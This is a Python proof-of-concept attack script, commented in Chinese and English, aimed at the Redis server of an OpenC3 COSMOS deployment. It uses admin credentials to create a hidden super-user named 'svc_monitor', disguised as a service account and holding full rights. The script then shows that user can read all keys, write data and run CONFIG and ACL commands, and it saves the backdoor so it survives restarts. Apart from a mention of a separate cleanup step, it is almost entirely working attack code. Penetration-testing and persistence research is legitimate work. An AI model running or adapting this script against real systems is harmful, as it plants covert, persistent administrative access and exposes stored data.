#!/usr/bin/env python3
"""
POC-02: Redis ACL Hidden Backdoor User Creation (攻擊腳本)
POC-02: Redis ACL 隱藏後門使用者建立（僅攻擊，不清理）

Target: OpenC3 COSMOS Redis (port 6379)
MITRE ATT&CK: T1136 (Create Account), T1098 (Account Manipulation)

此腳本只做攻擊（Step 1-7），不做清理。
攻擊完成後，後門使用者 svc_monitor 會留在 Redis 中，
讓你有時間手動驗證攻擊結果。

驗證完畢後，請執行 poc_02_cleanup.py 清除後門使用者。

Usage:
  # 攻擊
  python3 poc_02_redis_acl_backdoor.py --redis-host 172.18.0.3

  # 手動驗證（在另一個終端機）
  docker exec openc3-redis redis-cli --user admin --pass adminpassword ACL USERS
  docker exec openc3-redis redis-cli --user svc_monitor --pass 'b4ckd00r_p4ss!' PING
  docker exec openc3-redis redis-cli --user svc_monitor --pass 'b4ckd00r_p4ss!' ACL WHOAMI
  docker exec openc3-redis redis-cli --user admin --pass adminpassword ACL GETUSER svc_monitor
  docker exec openc3-redis cat /config/users.acl

  # 清理
  python3 poc_02_cleanup.py --redis-host 172.18.0.3
"""

import redis
import json
import time
import argparse
import os
from datetime import datetime

def create_output_dir(path):
    os.makedirs(path, exist_ok=True)

def log(msg, evidence_log):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = "[{}] {}".format(ts, msg)
    print(line)
    evidence_log.append(line)

def try_connect(host, port, username, password, evidence_log):
    """連線 Redis，admin 無法 PING 時 fallback 到 ACL WHOAMI / CONFIG GET"""
    try:
        r = redis.Redis(
            host=host, port=port,
            username=username, password=password,
            decode_responses=True, socket_timeout=5
        )
        try:
            r.ping()
            log("[SUCCESS] Connected as '{}' (PING OK)".format(username), evidence_log)
            return r
        except redis.exceptions.NoPermissionError:
            log("[INFO] PING denied for '{}', trying fallback...".format(username), evidence_log)
            try:
                whoami = r.acl_whoami()
                log("[SUCCESS] Connected as '{}' (ACL WHOAMI='{}')".format(username, whoami), evidence_log)
                return r
            except Exception:
                pass
            try:
                r.config_get("dir")
                log("[SUCCESS] Connected as '{}' (CONFIG GET OK)".format(username), evidence_log)
                return r
            except Exception as e2:
                log("[FAIL] All verification failed for '{}': {}".format(username, e2), evidence_log)
                return None
    except Exception as e:
        log("[FAIL] Cannot connect as '{}': {}".format(username, e), evidence_log)
        return None

def main():
    parser = argparse.ArgumentParser(
        description="POC-02: Redis ACL Hidden Backdoor User (攻擊腳本，不含清理)",
        epilog="清理請用: python3 poc_02_cleanup.py --redis-host HOST"
    )
    parser.add_argument("--redis-host", default="localhost")
    parser.add_argument("--redis-port", type=int, default=6379)
    parser.add_argument("--redis-user", default="admin",
                       help="Redis user (needs +@admin for ACL commands) [default: admin]")
    parser.add_argument("--redis-password", default="adminpassword")
    parser.add_argument("--backdoor-user", default="svc_monitor",
                       help="Backdoor username [default: svc_monitor]")
    parser.add_argument("--backdoor-pass", default="b4ckd00r_p4ss!",
                       help="Backdoor password [default: b4ckd00r_p4ss!]")
    parser.add_argument("--output-dir", default="./poc_results")
    args = parser.parse_args()

    evidence_log = []
    evidence = {
        "poc_id": "POC-02",
        "poc_name": "Redis ACL Hidden Backdoor User Creation",
        "mitre_attack": "T1136, T1098",
        "target": "{}:{}".format(args.redis_host, args.redis_port),
        "timestamp": datetime.now().isoformat(),
        "backdoor_user": args.backdoor_user,
        "steps": [],
        "success": False,
        "artifacts": [],
        "cleanup_required": True,
        "cleanup_command": "python3 poc_02_cleanup.py --redis-host {} --redis-port {} --redis-user {} --redis-password {} --backdoor-user {}".format(
            args.redis_host, args.redis_port, args.redis_user, args.redis_password, args.backdoor_user),
    }

    create_output_dir(args.output_dir)

    log("=" * 70, evidence_log)
    log("POC-02: Redis ACL 隱藏後門使用者（攻擊腳本）", evidence_log)
    log("POC-02: Redis ACL Hidden Backdoor User (ATTACK ONLY)", evidence_log)
    log("Target: {}:{}".format(args.redis_host, args.redis_port), evidence_log)
    log("Backdoor user: {}".format(args.backdoor_user), evidence_log)
    log("⚠ 此腳本不會自動清理，請手動執行 poc_02_cleanup.py", evidence_log)
    log("=" * 70, evidence_log)

    # ================================================================
    # STEP 1: Connect as admin
    # ================================================================
    log("\n[STEP 1] 連線到 Redis / Connecting...", evidence_log)
    r = try_connect(args.redis_host, args.redis_port,
                    args.redis_user, args.redis_password, evidence_log)
    if not r:
        evidence["steps"].append({"step": 1, "result": "FAIL"})
        evidence["log"] = evidence_log
        save_evidence(evidence, args.output_dir)
        return

    evidence["steps"].append({"step": 1, "action": "Connect", "result": "SUCCESS"})

    # ================================================================
    # STEP 2: Dump existing ACL (攻擊前基線)
    # ================================================================
    log("\n[STEP 2] 列舉現有 ACL 使用者（攻擊前基線）", evidence_log)
    log("[STEP 2] Dumping existing ACL (pre-attack baseline)...", evidence_log)
    acl_users_before = []
    try:
        acl_before = r.execute_command("ACL", "LIST")
        acl_users_before = r.execute_command("ACL", "USERS")
        log("[SUCCESS] 攻擊前使用者 ({} 個): {}".format(
            len(acl_users_before), acl_users_before), evidence_log)
        for entry in acl_before:
            log("  [ACL] {}".format(entry), evidence_log)
        evidence["steps"].append({
            "step": 2, "action": "ACL LIST (before)",
            "result": "SUCCESS",
            "user_count_before": len(acl_users_before),
            "users": acl_users_before,
            "acl_entries": acl_before,
        })
    except Exception as e:
        log("[FAIL] ACL LIST: {}".format(e), evidence_log)
        evidence["steps"].append({"step": 2, "result": "FAIL", "error": str(e)})

    # ================================================================
    # STEP 3: Check current user permissions
    # ================================================================
    log("\n[STEP 3] 確認當前使用者權限 / Checking permissions...", evidence_log)
    try:
        whoami = r.execute_command("ACL", "WHOAMI")
        user_info = r.execute_command("ACL", "GETUSER", whoami)
        log("[INFO] Current user: {}".format(whoami), evidence_log)
        log("[INFO] Permissions: {}".format(user_info), evidence_log)
        evidence["steps"].append({
            "step": 3, "action": "ACL WHOAMI + GETUSER",
            "result": "SUCCESS",
            "current_user": whoami,
            "permissions": str(user_info),
        })
    except Exception as e:
        log("[INFO] Step 3: {}".format(e), evidence_log)

    # ================================================================
    # STEP 4: Create hidden backdoor user
    # ================================================================
    log("\n[STEP 4] 建立隱藏後門使用者 / Creating backdoor user...", evidence_log)
    log("[INFO] Username: '{}' (偽裝成合法服務帳號)".format(args.backdoor_user), evidence_log)
    log("[INFO] Permissions: allkeys allchannels +@all (超級管理員)", evidence_log)

    try:
        result = r.execute_command(
            "ACL", "SETUSER", args.backdoor_user,
            "on",
            ">{}".format(args.backdoor_pass),
            "allkeys",
            "allchannels",
            "+@all",
        )
        log("[SUCCESS] ACL SETUSER result: {}".format(result), evidence_log)
        log("[IMPACT] 後門使用者已建立！權限比任何原始帳號都高", evidence_log)
        log("[IMPACT] admin 只有 +@admin，openc3 只有 +@read+@write", evidence_log)
        log("[IMPACT] 後門 svc_monitor 有 +@all + allkeys = 完整控制權", evidence_log)
        evidence["steps"].append({
            "step": 4, "action": "ACL SETUSER (create backdoor)",
            "result": "SUCCESS",
            "username": args.backdoor_user,
            "permissions_granted": "on allkeys allchannels +@all",
        })
    except Exception as e:
        log("[FAIL] ACL SETUSER failed: {}".format(e), evidence_log)
        evidence["steps"].append({"step": 4, "result": "FAIL", "error": str(e)})
        evidence["log"] = evidence_log
        save_evidence(evidence, args.output_dir)
        return

    # ================================================================
    # STEP 5: Verify backdoor user in ACL
    # ================================================================
    log("\n[STEP 5] 驗證後門使用者已存在 / Verifying backdoor...", evidence_log)
    try:
        acl_users_after = r.execute_command("ACL", "USERS")
        user_detail = r.execute_command("ACL", "GETUSER", args.backdoor_user)
        new_user_count = len(acl_users_after)
        old_user_count = len(acl_users_before) if acl_users_before else 0

        log("[SUCCESS] 攻擊後使用者 ({} 個): {}".format(new_user_count, acl_users_after), evidence_log)
        log("[PROOF] 使用者數量: {} → {} (+1)".format(old_user_count, new_user_count), evidence_log)
        log("[PROOF] 後門使用者詳細權限:", evidence_log)

        # 解析 ACL GETUSER 回傳（Redis 7 回傳 list 格式）
        if isinstance(user_detail, list):
            for i in range(0, len(user_detail), 2):
                if i + 1 < len(user_detail):
                    log("  {} = {}".format(user_detail[i], user_detail[i+1]), evidence_log)
        else:
            log("  {}".format(user_detail), evidence_log)

        evidence["steps"].append({
            "step": 5, "action": "Verify backdoor in ACL",
            "result": "SUCCESS",
            "user_count_before": old_user_count,
            "user_count_after": new_user_count,
            "users_after": acl_users_after,
            "backdoor_details": str(user_detail),
        })
    except Exception as e:
        log("[FAIL] Verification: {}".format(e), evidence_log)
        evidence["steps"].append({"step": 5, "result": "FAIL", "error": str(e)})

    # ================================================================
    # STEP 6: Login as backdoor user to prove full access
    # ================================================================
    log("\n[STEP 6] 使用後門帳號登入驗證 / Login as backdoor user...", evidence_log)
    try:
        r2 = redis.Redis(host=args.redis_host, port=args.redis_port,
                        username=args.backdoor_user, password=args.backdoor_pass,
                        decode_responses=True, socket_timeout=5)
        r2.ping()
        whoami2 = r2.execute_command("ACL", "WHOAMI")
        log("[SUCCESS] 後門帳號登入成功！ / Backdoor login succeeded!", evidence_log)
        log("[SUCCESS] ACL WHOAMI = '{}'".format(whoami2), evidence_log)

        # 6a: 證明可以寫入資料
        proof_value = "backdoor_user_has_full_access_{}".format(int(time.time()))
        r2.set("poc02:proof", proof_value)
        read_back = r2.get("poc02:proof")
        log("[PROOF] SET + GET 測試: wrote='{}', read='{}'".format(
            proof_value, read_back), evidence_log)
        log("[PROOF] 寫入驗證: {}".format(
            "MATCH ✓" if read_back == proof_value else "MISMATCH ✗"), evidence_log)

        # 6b: 證明可以讀取所有 key（包括遙測資料）
        keys_sample = []
        for key in r2.scan_iter(match="*", count=100):
            keys_sample.append(key)
            if len(keys_sample) >= 30:
                break
        log("[PROOF] 可存取 key 數量（取樣）: {}".format(len(keys_sample)), evidence_log)
        log("[PROOF] 前 10 個 key:", evidence_log)
        for k in keys_sample[:10]:
            key_type = r2.type(k)
            log("  [{}] {}".format(key_type, k), evidence_log)

        # 6c: 證明可以執行 CONFIG（比 openc3 帳號更多權限）
        try:
            cfg_dir = r2.config_get("dir")
            log("[PROOF] CONFIG GET dir = {} (openc3 帳號做不到！)".format(cfg_dir), evidence_log)
        except Exception as ce:
            log("[INFO] CONFIG GET: {}".format(ce), evidence_log)

        # 6d: 證明可以執行 ACL 指令（可以建立更多後門）
        try:
            acl_from_backdoor = r2.execute_command("ACL", "USERS")
            log("[PROOF] ACL USERS (從後門帳號): {} 個使用者".format(
                len(acl_from_backdoor)), evidence_log)
            log("[PROOF] 後門帳號可以建立更多後門（遞迴提權！）", evidence_log)
        except Exception as ae:
            log("[INFO] ACL from backdoor: {}".format(ae), evidence_log)

        # 清理 proof key
        r2.delete("poc02:proof")
        r2.close()

        evidence["steps"].append({
            "step": 6, "action": "Login + full access verification",
            "result": "SUCCESS",
            "whoami": whoami2,
            "write_test": "PASS" if read_back == proof_value else "FAIL",
            "keys_accessible": len(keys_sample),
            "sample_keys": keys_sample[:10],
            "can_config": True,
            "can_acl": True,
        })
        evidence["success"] = True
    except Exception as e:
        log("[FAIL] Backdoor login: {}".format(e), evidence_log)
        evidence["steps"].append({"step": 6, "result": "FAIL", "error": str(e)})

    # ================================================================
    # STEP 7: ACL SAVE — persist backdoor to users.acl file
    # ================================================================
    log("\n[STEP 7] ACL SAVE 持久化 / Persisting backdoor to users.acl...", evidence_log)
    try:
        save_result = r.execute_command("ACL", "SAVE")
        log("[SUCCESS] ACL SAVE result: {}".format(save_result), evidence_log)
        log("[CRITICAL] 後門帳號已寫入 users.acl 檔案！", evidence_log)
        log("[CRITICAL] 即使 Redis 重啟，後門帳號仍然存在！", evidence_log)
        log("[CRITICAL] Backdoor persisted to users.acl — survives restart!", evidence_log)
        evidence["steps"].append({
            "step": 7, "action": "ACL SAVE",
            "result": "SUCCESS",
            "impact": "Backdoor user persisted to users.acl file",
        })
        evidence["artifacts"].append("users.acl (modified with backdoor user '{}')".format(
            args.backdoor_user))
    except Exception as e:
        log("[FAIL] ACL SAVE: {}".format(e), evidence_log)
        evidence["steps"].append({"step": 7, "action": "ACL SAVE", "result": "FAIL", "error": str(e)})

    # ================================================================
    # SUMMARY — 不清理，提示手動驗證
    # ================================================================
    log("\n" + "=" * 70, evidence_log)
    log("[SUMMARY] POC-02 結果摘要", evidence_log)
    log("=" * 70, evidence_log)

    if evidence["success"]:
        log("[RESULT] POC-02 攻擊成功 / ATTACK SUCCEEDED", evidence_log)
        log("", evidence_log)
        log("[PROOF] 攻擊鏈:", evidence_log)
        log("  1. admin (+@admin) → ACL SETUSER 建立後門", evidence_log)
        log("  2. 後門 '{}' 擁有 allkeys +@all（超級管理員）".format(args.backdoor_user), evidence_log)
        log("  3. 後門可 PING/SET/GET/CONFIG/ACL（比任何原始帳號都強）", evidence_log)
        log("  4. ACL SAVE 持久化到 users.acl", evidence_log)
        log("", evidence_log)
        log("=" * 70, evidence_log)
        log("⚠  後門使用者仍在 Redis 中！請手動驗證後執行清理：", evidence_log)
        log("", evidence_log)
        log("  # 驗證後門存在：", evidence_log)
        log("  docker exec openc3-redis redis-cli --user admin --pass adminpassword ACL USERS", evidence_log)
        log("  docker exec openc3-redis redis-cli --user admin --pass adminpassword ACL GETUSER {}".format(
            args.backdoor_user), evidence_log)
        log("", evidence_log)
        log("  # 用後門帳號登入測試：", evidence_log)
        log("  docker exec openc3-redis redis-cli --user {} --pass '{}' PING".format(
            args.backdoor_user, args.backdoor_pass), evidence_log)
        log("  docker exec openc3-redis redis-cli --user {} --pass '{}' ACL WHOAMI".format(
            args.backdoor_user, args.backdoor_pass), evidence_log)
        log("  docker exec openc3-redis redis-cli --user {} --pass '{}' KEYS '*'".format(
            args.backdoor_user, args.backdoor_pass), evidence_log)
        log("", evidence_log)
        log("  # 查看 users.acl 是否已被竄改：", evidence_log)
        log("  docker exec openc3-redis cat /config/users.acl", evidence_log)
        log("", evidence_log)
        log("  # 清理後門：", evidence_log)
        log("  python3 poc_02_cleanup.py --redis-host {} --redis-port {} --redis-user {} --redis-password {} --backdoor-user {}".format(
            args.redis_host, args.redis_port, args.redis_user, args.redis_password, args.backdoor_user), evidence_log)
        log("=" * 70, evidence_log)
    else:
        log("[RESULT] POC-02 攻擊失敗 / ATTACK FAILED", evidence_log)
    log("=" * 70, evidence_log)

    r.close()
    evidence["log"] = evidence_log
    save_evidence(evidence, args.output_dir)

def save_evidence(evidence, output_dir):
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    filepath = os.path.join(output_dir, "poc_02_result_{}.json".format(ts))
    with open(filepath, "w") as f:
        json.dump(evidence, f, indent=2, ensure_ascii=False)
    print("\n[EVIDENCE] 結果已儲存: {}".format(filepath))

if __name__ == "__main__":
    main()
